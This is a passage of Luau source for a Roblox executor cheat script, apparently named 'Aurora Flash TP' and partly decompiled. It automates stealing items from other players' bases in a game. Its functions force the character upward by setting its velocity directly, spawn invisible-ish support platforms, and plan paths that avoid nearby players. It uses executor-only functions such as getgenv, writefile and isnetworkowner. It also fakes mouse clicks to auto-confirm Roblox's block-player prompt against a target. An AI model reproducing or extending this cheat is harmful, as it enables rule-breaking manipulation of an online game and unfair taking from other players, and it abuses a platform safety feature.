	local v2 = v1 and (if S.WasBlocked then S.GummyCharacter ~= LocalPlayer.Character else not S.WasBlocked)
	if v2 then
		S.GummyUntil = os.clock() + 3.05
		S.GummyCharacter = LocalPlayer.Character
	end
	S.WasBlocked = v1
end

function S.ComputeIncome(generation, arg, arg2)
	local v1 = S.Data.Animals and S.Data.Animals[generation]
	if not (v1) then
		return 0
	end
	generation = v1.Generation
	if generation then
	else
		local game_ = S.Data.Game and S.Data.Game.Game
		generation = (v1.Price or 0) * ((game_ and game_.AnimalGanerationModifier) or 0)
	end
	v1 = (arg and S.Data.Mutations) and S.Data.Mutations[arg]
	local v2, v3 = if v1 then 1 + v1.Modifier else 1, false
	if arg2 then
		if S.Data.Traits then
			arg, v1 = v3, v2
			for key, item in arg2 do
				key = S.Data.Traits[item]
				if key then
					if item == "Sleepy" then
						arg = true
					else
						v1 = v1 + key.MultiplierModifier
					end
				else
				end
			end
			v2, v3 = v1, arg
		else
		end
	else
	end
	v1 = generation * v2
	v1 = if v3 then v1 * 0.5 else v1
	return math.round(v1)
end

function S.IsInsideKiosk(arg)
	for key, item in S.Kiosks do
		key = item.Frame:PointToObjectSpace(arg)
		if math.abs(key.X) <= math.max(0.5, (item.Size.X * 0.5) - S.KIOSK_SLACK) then
			if math.abs(key.Z) <= math.max(0.5, (item.Size.Z * 0.5) - S.KIOSK_SLACK) then
				return true
			end
		end
	end
	return false
end

function S.FindCarpetTool(arg)
	local character, backpack = LocalPlayer.Character, LocalPlayer:FindFirstChild("Backpack")
	for key, item in S.CarpetNames do
		key = character and (character:FindFirstChild(item) or (backpack and backpack:FindFirstChild(item)))
		if (key and key:IsA("Tool")) and S.EquipTool(key) then
			if arg then
				item = os.clock() + 1
				while true do
					local v1 = ((S.Running and (key.Parent == character)) and (os.clock() < item)) and not S.IsCarpetReady(key)
					if not v1 then
						break
					end
					task.wait()
				end
			end
			return true
		end
	end
	return false
end

function S.GetRagdollRemaining()
	local v1, v2, max = ((type(getgenv) == "function") and tonumber(getgenv().AuroraRagdollUntil)) or 0, tonumber(LocalPlayer:GetAttribute("RagdollEndTime")) or 0, math.max
	local v3 = math.max(v2, v1) - Workspace:GetServerTimeNow()
	return max(0, v3)
end

function S.RiseToCeiling(target)
	local character = LocalPlayer.Character
	local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
	if (if primaryPart then not humanoid else not primaryPart) or (humanoid.Health <= 0) then
		local pack = table.pack(S.CharacterStatus())
		return S.Fail("RiseToCeiling: no live character", unpackn(pack))
	end
	S.SetCharacterFilter(character, primaryPart)
	local part, base = S.GetCharacterBox(character, primaryPart, true), target.Podium.Y - primaryPart.Position.Y
	local pack2, hit = S.IsSpotFree(primaryPart.Position, part)
	S.Log("RiseToCeiling start", "podiumY=" .. target.Podium.Y, "limit=" .. base, "volume", part.Size, "offset", part.Offset, S.CharacterStatus())
	if base <= 0 then
		local v1 = "limit=" .. base
		return S.Fail("RiseToCeiling: already at or above podium height", v1)
	end
	if not (pack2) then
		return S.Fail("RiseToCeiling: body overlaps something at start", "by", hit)
	end
	hit = Workspace:Blockcast(CFrame.new(primaryPart.Position + part.Offset), part.Size, Vector3.new(0, base, 0), S.RayParams)
	if if hit then not hit.Instance:IsDescendantOf(target.Model) else not hit then
		S.Fail("RiseToCeiling: no safe ceiling", "hit=" .. tostring(hit and hit.Instance:GetFullName()), "distance=" .. tostring(hit and hit.Distance), "targetModel", target.Model)
		warn("[Aurora Flash TP] No safe ceiling below the third-floor podium")
		return false
	end
	pack2, base = part.Offset.Y + (part.Size.Y * 0.5), humanoid.HipHeight + (primaryPart.Size.Y * 0.5)
	local v2 = (primaryPart.Position.Y + pack2) + hit.Distance
	local vec = (v2 - pack2) - S.CEILING_GAP
	local v3 = vec - base
	S.Log("RiseToCeiling plan", hit.Instance, "ceilingY=" .. v2, "topAboveRoot=" .. pack2, "feetBelowRoot=" .. base, "targetRootY=" .. vec, "platformTopY=" .. v3)
	local v4, v5, now, v6, v7, wait = primaryPart.Position.Y, primaryPart.Position.Y, os.clock(), false, 0, 0.016666666666666666
	while (vec - primaryPart.Position.Y) > 0.05 do
		if ((if S.Running then LocalPlayer.Character ~= character else not S.Running) or (humanoid.Health <= 0)) or not target.Model.Parent then
			primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			v2, pack2, hit = "running=" .. tostring(S.Running), "targetParent=" .. tostring(target.Model.Parent), table.pack(S.CharacterStatus())
			return S.Fail("RiseToCeiling: interrupted", v2, pack2, unpackn(hit))
		end
		if primaryPart.Position.Y > (v5 + 0.02) then
			v5, now = primaryPart.Position.Y, os.clock()
		else
			if (os.clock() - now) > S.RISE_STALL then
				v6 = true
				break
			end
		end
		if os.clock() >= v7 then
			v7 = os.clock() + 0.1
			S.Log("RiseToCeiling tick", "remaining=" .. (vec - primaryPart.Position.Y), S.CharacterStatus())
		else
		end
		primaryPart.AssemblyLinearVelocity = Vector3.new(0, math.min(S.RISE_SPEED, (vec - primaryPart.Position.Y) / math.max(wait, 0.004166666666666667)), 0)
		wait = RunService.Heartbeat:Wait()
		now = if wait > 0.2 then now + wait else now
	end
	primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
	if v6 then
		v2, hit = S.IsSpotFree(primaryPart.Position + Vector3.new(0, 0.3, 0), part)
		S.Log("RiseToCeiling stalled", "rose=" .. (primaryPart.Position.Y - v4), "remaining=" .. (vec - primaryPart.Position.Y), "above", hit, S.CharacterStatus())
		if (primaryPart.Position.Y - v4) < 0.5 then
			pack2 = table.pack(S.CharacterStatus())
			return S.Fail("RiseToCeiling: never started rising", "above", hit, unpackn(pack2))
		end
	end
	if (if S.Running then LocalPlayer.Character ~= character else not S.Running) or (humanoid.Health <= 0) then
		hit = table.pack(S.CharacterStatus())
		return S.Fail("RiseToCeiling: died or stopped after rising", unpackn(hit))
	end
	humanoid = vec - primaryPart.Position.Y
	if humanoid > 1 then
		pack2, hit = "short=" .. humanoid, table.pack(S.CharacterStatus())
		return S.Fail("RiseToCeiling: stopped short of the calculated height", pack2, unpackn(hit))
	end
	if math.abs(humanoid) > 0.02 then
		if S.IsSpotFree(Vector3.new(primaryPart.Position.X, vec, primaryPart.Position.Z), part) then
			primaryPart.CFrame = CFrame.new(primaryPart.Position.X, vec, primaryPart.Position.Z) * primaryPart.CFrame.Rotation
		end
	end
	pack2, humanoid = S.IsSpotFree(primaryPart.Position, part)
	if pack2 then
	else
		character = nil
		for i = 0.1, 3, 0.1 do
			vec = Vector3.new(primaryPart.Position.X, primaryPart.Position.Y - i, primaryPart.Position.Z)
			if S.IsSpotFree(vec, part) then
				character = vec.Y
				break
			end
		end
		if not character then
			hit = table.pack(S.CharacterStatus())
			return S.Fail("RiseToCeiling: body overlaps after rising", "by", humanoid, unpackn(hit))
		end
		S.Log("RiseToCeiling: overlapped the ceiling, stepping back down", "by", humanoid, "drop=" .. (primaryPart.Position.Y - character))
		primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		primaryPart.CFrame = CFrame.new(primaryPart.Position.X, character, primaryPart.Position.Z) * primaryPart.CFrame.Rotation
		v3 = character - base
	end
	base = target.PodiumModel:FindFirstChild("Base")
	vec = base and (base:FindFirstChild("Spawn"))
	pack2 = vec and (vec:FindFirstChild("PromptAttachment"))
	S.Log("RiseToCeiling reached", "rose=" .. (primaryPart.Position.Y - v4), "toPrompt=" .. tostring((pack2 and pack2:IsA("Attachment")) and (pack2.WorldPosition - primaryPart.Position).Magnitude), S.CharacterStatus())
	S.RemoveSupport()
	base = Instance.new("Part")
	base.Name = "AuroraFlashSupport"
	base.Anchored = true
	base.CanCollide = true
	base.CanTouch = false
	base.Size = Vector3.new(part.Size.X + 1, 0.5, part.Size.Z + 1)
	base.CFrame = CFrame.new(primaryPart.Position.X, v3 - (base.Size.Y * 0.5), primaryPart.Position.Z)
	base.Transparency = 0.45
	base.Material = Enum.Material.ForceField
	base.Color = Color3.fromRGB(90, 170, 220)
	base.Parent = Workspace
	S.Support = base
	primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
	return true
end

function S.Fail(arg, ...)
	S.LastFail = arg
	S.Log("FAIL", arg, ...)
	return false
end

function S.CheckPathLastThreeStuds(arg, arg2, arg3, pos)
	if not (pos) then
		return S.CanMoveWithMargin(arg, arg2, arg3)
	end
	pos = arg2 - arg
	if pos.Magnitude <= 3 then
		return S.CanMoveTo(arg, arg2, arg3)
	end
	local v1 = arg2 - (pos.Unit * 3)
	local v2, v3 = S.CanMoveWithMargin(arg, v1, arg3)
	if not (v2) then
		return v2, v3
	end
	return S.CanMoveTo(v1, arg2, arg3)
end

function S.DebugLog(...)
	if type(getgenv) == "function" then
		if not (getgenv().AuroraDebugLog == true) then
			return
		end
	else
		return
	end
	local pack = table.pack(...)
	for i = 1, pack.n, 1 do
		local pos = pack[i]
		if typeof(pos) == "Vector3" then
			pack[i] = string.format("(%.2f, %.2f, %.2f)", pos.X, pos.Y, pos.Z)
		elseif typeof(pos) == "Instance" then
			pack[i] = pos:GetFullName()
		elseif type(pos) == "number" then
			pack[i] = string.format("%.3f", pos)
		else
			pack[i] = tostring(pos)
		end
	end
	local text = string.format("%s %s %.3f %s\n", os.date("%H:%M:%S"), string.sub(game.JobId, 1, 8), os.clock(), table.concat(pack, " ", 1, pack.n))
	if ((type(appendfile) == "function") and (type(isfile) == "function")) and isfile(S.LOG_FILE) then
		pcall(appendfile, S.LOG_FILE, text)
	elseif type(writefile) == "function" then
		pcall(writefile, S.LOG_FILE, text)
	end
end

function S.DistanceToSegment(pos, pos2, pos3)
	local vec = Vector3.new(pos.X, 0, pos.Z)
	local pos4, pos5 = Vector3.new(pos2.X, 0, pos2.Z) - vec, Vector3.new(pos3.X, 0, pos3.Z) - vec
	return (pos5 - (pos4 * (((pos4:Dot(pos4) > 0.0001) and math.clamp(pos5:Dot(pos4) / pos4:Dot(pos4), 0, 1)) or 0))).Magnitude
end

function S.FilterCrowdNearPoints(arg, arg2)
	local list = {}
	for key, item in arg do
		local position, v1 = item.Root.Position, false
		for key2, item2 in arg2 do
			if ((item2 - position) * Vector3.new(1, 0, 1)).Magnitude <= item.Reach then
				v1 = true
				break
			end
		end
		if item.Root.Parent then
			if not (v1) then
				list[#list + 1] = item
			end
		end
	end
	return list
end

function S.BlockPlayer(arg)
	local firstChild = Players:FindFirstChild(arg)
	if firstChild then
		if firstChild:IsA("Player") then
			if firstChild == LocalPlayer then
				return nil
			end
		else
			return nil
		end
	else
		return nil
	end
	local CoreGui, GuiService, now = game:GetService("CoreGui"), game:GetService("GuiService"), os.clock()
	if not (pcall(game:GetService("StarterGui").SetCore, game:GetService("StarterGui"), "PromptBlockPlayer", firstChild)) then
		return nil
	end
	local virtualInputManager, v1, now2, v2 = Instance.new("VirtualInputManager"), os.clock() + 3
	while true do
		arg = (os.clock() < v1) and S.Running
		if not arg then
			break
		end
		RunService.RenderStepped:Wait()
		local blockingModalScreen
		for key, item in CoreGui:GetChildren() do
			key = (item.Name == "FoundationOverlay") and item:FindFirstChild("SafeAreaFrame")
			blockingModalScreen = key and (key:FindFirstChild("BlockingModalScreen"))
			if blockingModalScreen then
				break
			end
		end
		if blockingModalScreen then
			local buttons = blockingModalScreen:FindFirstChild("Buttons", true)
			local inst2 = buttons and (buttons:FindFirstChild("3"))
			if inst2 then
				if inst2:IsA("GuiObject") then
					if inst2.AbsoluteSize.X > 0 then
						buttons = inst2.AbsolutePosition + (inst2.AbsoluteSize / 2)
						if v2 then
							if (buttons - v2).Magnitude < 0.5 then
								local v3, v4 = buttons.Y + GuiService:GetGuiInset().Y, game
								virtualInputManager:SendMouseButtonEvent(buttons.X, v3, 0, true, v4, 0)
								v4 = game
								virtualInputManager:SendMouseButtonEvent(buttons.X, v3, 0, false, v4, 0)
								now2 = now2 or os.clock()
							else
							end
						else
						end
						v2 = buttons
					else
					end
				else
				end
			else
			end
		else
			if now2 then
				break
			end
		end
	end
	CoreGui, virtualInputManager, v1 = firstChild.Name, tostring, now2 ~= nil
	arg, GuiService = "clicked=" .. virtualInputManager(v1), if now2 then string.format("%.3f", now2 - now) else "n/a"
	S.Log("PreBlock", CoreGui, arg, "promptLead=" .. GuiService)
	return now2
end

function S.Theta_Plan(pos, pos2, part, arg, arg2, upVector)
	local now, v1 = os.clock(), 2
	local v2 = (part.Size.X * 0.5) + 0.75
	local v3, v4 = v2 + S.THETA_MARGIN, math.min(pos.X, pos2.X) - upVector
	local rightVector, v5 = math.max(pos.X, pos2.X) + upVector, math.min(pos.Z, pos2.Z) - upVector
	local lookVector, v6 = math.max(pos.Z, pos2.Z) + upVector, math.ceil((rightVector - v4) / v1) + 1
	local v7 = math.ceil((lookVector - v5) / v1) + 1
	if (v6 * v7) > 90000 then
		return nil
	end
	local create = table.create(v6 * v7, 0)
	local function v8(arg3, arg4, arg5, arg6, arg7, arg8)
		local v9, maxVal, minVal = arg8 or 2, math.max(0, math.floor(((arg3 - arg5) - v4) / v1)), math.min(v6 - 1, math.ceil(((arg3 + arg5) - v4) / v1))
		for i = math.max(0, math.floor(((arg4 - arg6) - v5) / v1)), math.min(v7 - 1, math.ceil(((arg4 + arg6) - v5) / v1)), 1 do
			arg8 = v5 + (i * v1)
			for i2 = maxVal, minVal, 1 do
				arg5 = (i2 + (i * v6)) + 1
				if create[arg5] < v9 then
					if arg7 then
						if arg7(v4 + (i2 * v1), arg8) then
							create[arg5] = v9
						end
					else
						create[arg5] = v9
					end
				end
			end
		end
	end
	S.Theta.Overlap.FilterDescendantsInstances = S.RayParams.FilterDescendantsInstances
	S.Theta.Overlap.CollisionGroup = S.RayParams.CollisionGroup
	local cframe, vec = CFrame.new((v4 + rightVector) * 0.5, pos.Y + part.Offset.Y, (v5 + lookVector) * 0.5), Vector3.new(rightVector - v4, part.Size.Y, lookVector - v5)
	for key, item in Workspace:GetPartBoundsInBox(cframe, vec, S.Theta.Overlap) do
		local cFrame = item.CFrame
		local pos3 = item.Size * 0.5
		rightVector, upVector, lookVector = cFrame.RightVector, cFrame.UpVector, cFrame.LookVector
		part, key, item = ((math.abs(rightVector.X) * pos3.X) + (math.abs(upVector.X) * pos3.Y)) + (math.abs(lookVector.X) * pos3.Z), ((math.abs(rightVector.Z) * pos3.X) + (math.abs(upVector.Z) * pos3.Y)) + (math.abs(lookVector.Z) * pos3.Z), {{v3, 1}, {v2, 2}}
		for key2, item2 in item do
			local v10 = item2[1]
			key2 = item2[2]
			if math.abs(upVector.Y) > 0.98 then
				local v11 = cFrame.Y
				v8(cFrame.X, cFrame.Z, part + v10, key + v10, function(arg9, arg10)
					local localPoint = cFrame:PointToObjectSpace(Vector3.new(arg9, v11, arg10))
					return (math.abs(localPoint.X) <= (pos3.X + v10)) and (math.abs(localPoint.Z) <= (pos3.Z + v10))
				end, key2)
			else
				v8(cFrame.X, cFrame.Z, part + v10, key + v10, nil, key2)
			end
		end
	end
	for key3, item3 in S.Kiosks do
		local frame = item3.Frame
		upVector = item3.Size * 0.5
		local v12 = (math.max(0.5, upVector.X - S.KIOSK_SLACK) + 0.5) + 0.75
		local v13 = (math.max(0.5, upVector.Z - S.KIOSK_SLACK) + 0.5) + 0.75
		local v14, v15, v16 = (math.abs(frame.RightVector.X) * v12) + (math.abs(frame.LookVector.X) * v13), (math.abs(frame.RightVector.Z) * v12) + (math.abs(frame.LookVector.Z) * v13), frame.Y
		v8(frame.X, frame.Z, v14, v15, function(arg11, arg12)
			local localPoint2 = frame:PointToObjectSpace(Vector3.new(arg11, v16, arg12))
			return (math.abs(localPoint2.X) <= v12) and (math.abs(localPoint2.Z) <= v13)
		end)
	end
	rightVector = S.Theta.Blocked
	for key4, item4 in rightVector do
		if item4.Parent then
			cframe, key4 = item4.CFrame, item4.Size * 0.5
			part, vec = ((math.abs(cframe.RightVector.X) * key4.X) + (math.abs(cframe.UpVector.X) * key4.Y)) + (math.abs(cframe.LookVector.X) * key4.Z), ((math.abs(cframe.RightVector.Z) * key4.X) + (math.abs(cframe.UpVector.Z) * key4.Y)) + (math.abs(cframe.LookVector.Z) * key4.Z)
			v8(cframe.X, cframe.Z, (part + v2) + (S.BLOCKED_PAD * 0.5), (vec + v2) + (S.BLOCKED_PAD * 0.5), nil, 1)
			v8(cframe.X, cframe.Z, part + v2, vec + v2, nil, 2)
		end
	end
	for key5, item5 in arg2 do
		if item5.Root.Parent then
			local position = item5.Root.Position
			local v17 = item5.Reach + 0.5
			v8(position.X, position.Z, v17, v17, function(arg13, arg14)
				return (((arg13 - position.X) ^ 2) + ((arg14 - position.Z) ^ 2)) <= (v17 * v17)
			end)
		end
	end
	local v18 = 4
	local v19 = (S.THETA_MARGIN + 4) ^ 2
	local function v20(arg15)
		local v21 = arg15 - 1
		local v22, v23 = v4 + ((v21 % v6) * v1), v5 + ((v21 // v6) * v1)
		return ((((v22 - pos.X) ^ 2) + ((v23 - pos.Z) ^ 2)) <= v19) or ((((v22 - pos2.X) ^ 2) + ((v23 - pos2.Z) ^ 2)) <= v19)
	end
	local function v24(arg16)
		return create[arg16] < 2
	end
	local function v25(arg17)
		local v26 = create[arg17]
		return (v26 == 0) or ((v26 == 1) and v20(arg17))
	end
	local function v27(arg18)
		return if create[arg18] == 1 then if v20(arg18) then 0 else v18 else 0
	end
	local function v28(pos4)
		local clamped, clamped2 = math.clamp(math.floor(((pos4.X - v4) / v1) + 0.5), 0, v6 - 1), math.clamp(math.floor(((pos4.Z - v5) / v1) + 0.5), 0, v7 - 1)
		for i3 = 0, 6, 1 do
			local v29, v30 = 1 / 0
			for i4 = math.max(0, clamped2 - i3), math.min(v7 - 1, clamped2 + i3), 1 do
				for i5 = math.max(0, clamped - i3), math.min(v6 - 1, clamped + i3), 1 do
					local v31 = (i5 + (i4 * v6)) + 1
					if v24(v31) then
						local v32 = (((v4 + (i5 * v1)) - pos4.X) ^ 2) + (((v5 + (i4 * v1)) - pos4.Z) ^ 2)
						if v32 < v29 then
							v29, v30 = v32, v31
						else
						end
					else
					end
				end
			end
			if v30 then
				return v30
			end
		end
		return nil
	end
	lookVector, v2 = v28(pos), v28(pos2)
	if if lookVector then not v2 else not lookVector then
		S.Log("Theta: no free start or goal cell", "start=" .. tostring(lookVector), "goal=" .. tostring(v2))
		return nil
	end
	local function v33(arg19)
		local v34 = arg19 - 1
		return v34 % v6, v34 // v6
	end
	local function v35(arg20, arg21)
		local v36, v37 = v33(arg20)
		local v38, v39 = v33(arg21)
		return math.sqrt(((v36 - v38) ^ 2) + ((v37 - v39) ^ 2))
	end
	local function list(arg22, ceiled)
		local v40, v41 = v33(arg22)
		local v42, v43 = v33(ceiled)
		ceiled = math.ceil(math.max(math.abs(v42 - v40), math.abs(v43 - v41)) * 2)
		for i6 = 1, ceiled - 1, 1 do
			arg22 = i6 / ceiled
			if not (v25((math.floor((v40 + ((v42 - v40) * arg22)) + 0.5) + (math.floor((v41 + ((v43 - v41) * arg22)) + 0.5) * v6)) + 1)) then
				return false
			end
		end
		return true
	end
	local tbl, tbl2, list2, tbl3, list3 = {[lookVector] = 0}, {[lookVector] = lookVector}, {}, {lookVector}, {}
	setmulti(list3, 0, v35(lookVector, v2))
	local function v44(arg23, arg24)
		local v45 = #tbl3 + 1
		tbl3[v45] = arg23
		list3[v45] = arg24
		while v45 > 1 do
			local v46 = v45 // 2
			if list3[v46] <= arg24 then
				break
			end
			tbl3[v45], list3[v45] = tbl3[v46], list3[v46]
			v45 = v46
		end
		tbl3[v45] = arg23
		list3[v45] = arg24
	end
	local function v47()
		local v48, v49, v50 = tbl3[1], tbl3[#tbl3], list3[#list3]
		tbl3[#tbl3], list3[#list3] = nil, nil
		local v51 = #tbl3
		if v51 > 0 then
			local v52 = 1
			while true do
				local v53 = v52 * 2
				if v53 > v51 then
					break
				end
				v53 = if v53 < v51 then if list3[v53 + 1] < list3[v53] then v53 + 1 else v53 else v53
				if list3[v53] >= v50 then
					break
				end
				tbl3[v52], list3[v52] = tbl3[v53], list3[v53]
				v52 = v53
			end
			tbl3[v52] = v49
			list3[v52] = v50
		end
		return v48
	end
	local tbl4 = {
		{1, 0},
		{-1, 0},
		{0, 1},
		{0, -1},
		{1, 1},
		{1, -1},
		{-1, 1},
		{-1, -1},
	}
	local function vec2(list4)
		local v54, v55 = v33(list4)
		list4 = {}
		for key6, item6 in tbl4 do
			local v56, v57 = v54 + item6[1], v55 + item6[2]
			if v56 >= 0 then
				if v56 < v6 then
					if v57 >= 0 then
						if v57 < v7 then
							local v58, v59 = (v56 + (v57 * v6)) + 1, ((item6[1] == 0) or (item6[2] == 0)) or (v24(((v54 + item6[1]) + (v55 * v6)) + 1) and v24((v54 + ((v55 + item6[2]) * v6)) + 1))
							if v24(v58) then
								if v59 then
									list4[#list4 + 1] = v58
								end
							end
						end
					end
				end
			end
		end
		return list4
	end
	vec, arg2 = false, 0
	while #tbl3 > 0 do
		part = v47()
		if list2[part] then
		else
			upVector = tbl2[part]
			if (upVector ~= part) and not list(upVector, part) then
				cframe, v8 = 1 / 0, upVector
				for key7, item7 in vec2(part) do
					if list2[item7] then
						rightVector = (tbl[item7] + v35(item7, part)) + v27(part)
						if rightVector < cframe then
							cframe, v8 = rightVector, item7
						else
						end
					else
					end
				end
				tbl[part] = cframe
				tbl2[part] = v8
			end
			v3 = vec
			if part == v2 then
				vec = true
				break
			end
			list2[part] = true
			arg2 += 1
			if arg2 > 60000 then
				vec = v3
				break
			end
			v28 = tbl2[part]
			for key8, item8 in vec2(part) do
				if not (list2[item8]) then
					local v60, v61 = (tbl[v28] + v35(v28, item8)) + v27(item8), tbl[item8]
					if if v61 then v60 < tbl[item8] else not v61 then
						tbl[item8] = v60
						tbl2[item8] = v28
						v44(item8, v60 + v35(item8, v2))
					end
				end
			end
		end
	end
	if not vec then
		S.Log("Theta: no route", "cells=" .. (v6 * v7), "expanded=" .. arg2, "took=" .. (os.clock() - now))
		return nil
	end
	if v2 == lookVector then
		return {pos2}
	end
	list, v35 = {}, v2
	while v35 ~= lookVector do
		table.insert(list, 1, v35)
		v35 = tbl2[v35]
	end
	cframe = {}
	for key9, item9 in list do
		upVector, v27 = v33(item9)
		vec2 = if key9 == #list then pos2 else Vector3.new(v4 + (upVector * v1), pos.Y, v5 + (v27 * v1))
		tbl2 = Workspace:Raycast(Vector3.new(vec2.X, pos.Y + 3, vec2.Z), Vector3.new(0, -10, 0), S.RayParams)
		if tbl2 then
			if tbl2.Normal.Y < 0.65 then
				S.Log("Theta: waypoint has no floor", vec2)
				return nil
			end
		else
			S.Log("Theta: waypoint has no floor", vec2)
			return nil
		end
		rightVector, item9 = #cframe + 1, if key9 == #list then pos2 else Vector3.new(vec2.X, tbl2.Position.Y + arg, vec2.Z)
		cframe[rightVector] = item9
	end
	S.Log("Theta: route", "waypoints=" .. #cframe, "cells=" .. (v6 * v7), "expanded=" .. arg2, "took=" .. string.format("%.3f", os.clock() - now))
	return cframe
end

-- ============================================================================
-- Liens entre les fonctions (reecrits)
-- ============================================================================
S.Crowd = {
	Others = S.GetOtherCharacters,
	Gap = S.DistanceToSegment,
	Clear = S.Vis_IsClear,
	List = S.Crowd_Snapshot,
	Mark = S.FilterCrowdNearPoints,
	PadExit = S.PushOutOfKiosks,
}
S.Plot = {Footprint = S.GetPlotBounds, Stairs = S.GetPlotObstacles}
S.Vis.Plan = S.Vis_Plan
S.Theta.Plan = S.Theta_Plan
S.Route.Plan = S.PlanRoute

local function getParts()
	local character = LocalPlayer.Character
	local root = character and character.PrimaryPart
	local humanoid = character and character:FindFirstChildWhichIsA("Humanoid")
	if root and humanoid then
		return character, root, humanoid
	end
	return nil
end

local function isStealing()
	local character = LocalPlayer.Character
	local value = LocalPlayer:GetAttribute("Stealing") or (character and character:GetAttribute("Stealing"))
	return value ~= nil and value ~= false
end

function S.CharacterStatus()
	local character, root, humanoid = getParts()
	if not character then
		return "character=none"
	end
	return "pos=" .. tostring(root.Position), "health=" .. humanoid.Health, "floor=" .. humanoid.FloorMaterial.Name
end

function S.BlockedStatus()
	return "gummy=" .. S.GetGummyRemaining(), "ragdoll=" .. S.GetRagdollRemaining(), "blockTools=" .. tostring(LocalPlayer:GetAttribute("BlockTools"))
end

function S.IsFlashBlocked()
	S.TrackBlockTools()
	return LocalPlayer:GetAttribute("BlockTools") == true or S.GetGummyRemaining() > 0 or S.GetRagdollRemaining() > 0
end

function S.IsRagdolled(humanoid)
	local state = humanoid:GetState()
	return S.GetRagdollRemaining() > 0
		or LocalPlayer:GetAttribute("Ragdoll") == true
		or state == Enum.HumanoidStateType.Physics
		or state == Enum.HumanoidStateType.Ragdoll
		or state == Enum.HumanoidStateType.FallingDown
end

-- Deplacement -----------------------------------------------------------------
function S.StopMoving()
	local _, root = getParts()
	if root then
		root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
	end
end

function S.ReleaseJump()
	S.HoldJump(false)
end

function S.RemoveSupport()
	local support = S.Support
	S.Support = nil
	if support then
		support:Destroy()
	end
end

function S.OnCharacterRemoving()
	S.RemoveSupport()
	S.RestoreHumanoid()
end

function S.MarkBlocked(part)
	if typeof(part) == "Instance" and part:IsA("BasePart") and not table.find(S.Theta.Blocked, part) then
		table.insert(S.Theta.Blocked, part)
	end
end

function S.IsSamePlace(a, b)
	return (a - b).Magnitude <= 1.5
end

function S.OwnsPart(part)
	if type(isnetworkowner) ~= "function" then
		return true
	end
	local ok, owned = pcall(isnetworkowner, part)
	return not ok or owned == true
end

function S.IsReadyToMove(root, humanoid)
	return S.OwnsPart(root) and humanoid.FloorMaterial ~= Enum.Material.Air
end

-- Saute les points intermediaires alignes, pour ne pas s'arreter a chacun
function S.SkipWaypoints(root, points, index)
	local from = points[index - 1] or root.Position
	local last = index
	while last < #points do
		local a = (points[last] - from) * Vector3.new(1, 0, 1)
		local b = (points[last + 1] - points[last]) * Vector3.new(1, 0, 1)
		if a.Magnitude > 0.05 and b.Magnitude > 0.05 and a.Unit:Dot(b.Unit) < 0.9999 then
			break
		end
		last += 1
	end
	if last < #points then
		S.Route.Stats.MidStops += 1
	end
	return last
end

local carpetSince = setmetatable({}, WEAK)
function S.IsCarpetReady(tool)
	carpetSince[tool] = carpetSince[tool] or os.clock()
	if os.clock() - carpetSince[tool] >= 0.1 then
		carpetSince[tool] = nil
		return true
	end
	return false
end

-- Bases -----------------------------------------------------------------------
function S.GetPlotFrame(plot)
	local mainRoot = plot:FindFirstChild("MainRoot")
	return if mainRoot and mainRoot:IsA("BasePart") then mainRoot.CFrame else plot:GetPivot()
end

function S.PodiumHasPrompt(podium)
	return S.HasStealPrompt({PodiumModel = podium}) ~= nil
end

local podiumLift
-- Hauteur entre le pivot d'un podium et la surface ou l'on se tient
local function measureLift(podiums)
	if podiumLift then
		return podiumLift
	end
	local params = newRay()
	local ignore = {}
	for _, player in Players:GetPlayers() do
		if player.Character then
			table.insert(ignore, player.Character)
		end
	end
	params.FilterDescendantsInstances = ignore
	for _, podium in podiums:GetChildren() do
		local ok, pivot = pcall(podium.GetPivot, podium)
		local hit = ok and Workspace:Raycast(pivot.Position + Vector3.new(0, 3, 0), Vector3.new(0, -10, 0), params)
		if hit and hit.Instance:IsDescendantOf(podiums.Parent) and hit.Normal.Y >= 0.95 then
			podiumLift = pivot.Position.Y - hit.Position.Y
			return podiumLift
		end
	end
	return 0
end

function S.GetPodiumBands(podiums)
	local bands = {}
	for _, height in S.GetFloorHeights(podiums) do
		if #bands == 0 or height - bands[#bands] > 6 then
			table.insert(bands, height)
		end
	end
	local lift = measureLift(podiums)
	S.BandEpsilon = 0.01
	for index, height in bands do
		-- jamais au-dessus du pivot : GetFloorBand compare la hauteur du pivot a ces valeurs
		bands[index] = math.min(height - lift, height - S.BandEpsilon)
	end
	return bands
end

local RARITY = {
	Common = 1, Rare = 2, Epic = 3, Legendary = 4, Mythic = 5, ["Brainrot God"] = 6,
	Secret = 8, OG = 9, Admin = 10,
}
function S.RarityRank(rarity)
	return if rarity == nil then 0 else RARITY[rarity] or 7
end

function S.IsOnTargetFloor(target)
	local character, root, humanoid = getParts()
	if not character then
		return false
	end
	S.SetCharacterFilter(character, root)
	local foot = humanoid.HipHeight + root.Size.Y * 0.5
	return S.IsInsideStealRange(root.Position, target, foot + 0.3, root.Size, humanoid.HipHeight, true)
end

-- Vol automatique --------------------------------------------------------------
function S.IsBypass()
	return S.Settings.Mode == "Bypass"
end

function S.IsSessionAlive(session)
	return S.Running and S.Session == session and not session.Closed
end

function S.IsGrabRunning()
	return S.Session ~= nil and S.IsSessionAlive(S.Session)
end

S.AutoGrab = {State = S.Grab}
function S.AutoGrab.Start(target)
	if not S.Running or not target then
		return
	end
	local session = S.Session
	if session and not session.Closed then
		if session.Target.PodiumModel == target.PodiumModel and session.Character == LocalPlayer.Character then
			session.Target = target
			return
		end
		S.FinishAutoGrab(session, "Switching target")
	end
	if not S.RunActive then
		S.RunPreBlock = false
	end
	session = {Target = target, Character = LocalPlayer.Character, Connections = {}, Snapped = false}
	S.Session = session
	S.Grab.Name = target.Name
	S.Grab.Enabled = true
	S.Grab.Status = "Waiting for target range"
	task.spawn(S.AutoGrab_Loop, session)
end
function S.AutoGrab.Stop()
	if S.Session then
		S.FinishAutoGrab(S.Session, "Stopped")
	end
end
S.AutoGrab.Target = S.GetCurrentTarget
-- debut / fin d'un Flash : le Pre Block ne sert que pour le vol qui suit ce Flash
function S.AutoGrab.SetRun(active, value)
	S.RunActive = active
	if active then
		S.RunPreBlock = value == true
	elseif not value then
		S.RunPreBlock = false
	end
end

function S.ShouldPreBlock(session)
	return S.RunPreBlock == true and S.IsSessionAlive(session) and not session.Blocked
end

S.PreBlock = {}
function S.PreBlock.Block()
